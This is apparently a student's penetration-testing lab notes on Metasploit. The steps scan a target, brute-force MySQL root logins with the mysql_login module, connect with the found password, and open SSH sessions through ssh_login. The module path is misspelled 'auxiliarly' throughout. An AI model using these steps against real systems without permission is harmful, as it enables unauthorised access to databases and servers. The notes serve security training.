# Lab 5-1 Metasploit/MYSQL 

### MySQL Steps:

Run `db_nmap` scan with `-sV` `-A` options to get information about the target. See MySQL running on 3306

`msf5> search mysql` = searches modules for mysql vulnerabilities... we will look at `10`

`auxiliarly/scanner/mysql/mysql_login ... normal ... No ... MySQL Login Utility`

With the name of a module, you are able to "use it" -- auxiliary modules do not require a payload but allow more than exploitation, such as scanning, fuzzing, and sniffing.

- `use auxiliarly/scanner/mysql/mysql_login`

- `msf5 auxiliarly(scanner/mysql/mysql_login) > info` or `options` = shows information about this module, including, when executed, the target IP/host (RHOSTS), target port (RPORTS), etc. as necessary. Info also shows acknowledgements and references, including its CVE

MySQL_Login Module should set `RHOSTS` `RPORT` `USERNAME` (default: root) `set USER_AS_PASS true` (and use `unset` to unset something)

`msf5 auxiliarly(scanner/mysql/mysql_login) > exploit` = to execute ... you should now be able to see the password if it worked!

- connect to MySQL db using mysql -u root -p password -h 192.168.ip.addr

SSH Steps:

`use auxiliarly/scanner/ssh/ssh_login` module

set `options` and `exploit`

You can now view `sessions` to see active sessions

To use a session listed, use the command: `sessions -i [SESSION_NUMBER]`
